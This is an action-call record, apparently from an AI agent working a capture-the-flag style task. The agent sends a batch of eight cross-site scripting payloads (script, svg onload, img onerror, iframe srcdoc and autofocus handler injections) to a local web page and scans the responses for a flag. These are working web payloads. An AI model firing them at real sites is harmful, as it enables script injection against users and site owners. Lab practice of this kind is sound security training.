# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量提交多种 XSS 逃逸 payload，检测响应是否出现 flag 或成功提示","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"solution":"{{params(payload)}}"},"fuzztag":true,"keyword":"flag","max-body-size":2000,"method":"POST","regexp-match":"(?i)(flag\\{|congrat|success|well done|great|solved)","timeout":10,"url":"http://127.0.0.1:32972/page","variables":{"payload":["\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\"\u003e\u003csvg onload=alert('XSS')\u003e","\u003cimg src=x onerror=alert('XSS')\u003e","\" onmouseover=\"alert('XSS')","\"\u003e\u003ciframe srcdoc=\"\u003cscript\u003ealert('XSS')\u003c/script\u003e\"\u003e","\"\u003e\u003cbody onload=alert('XSS')\u003e","\"\u003e\u003cscript\u003ealert(\"XSS\")\u003c/script\u003e","x\" onfocus=\"alert('XSS')\" autofocus=\""]}},"identifier":"xss_payload_flag_hunt"}
```

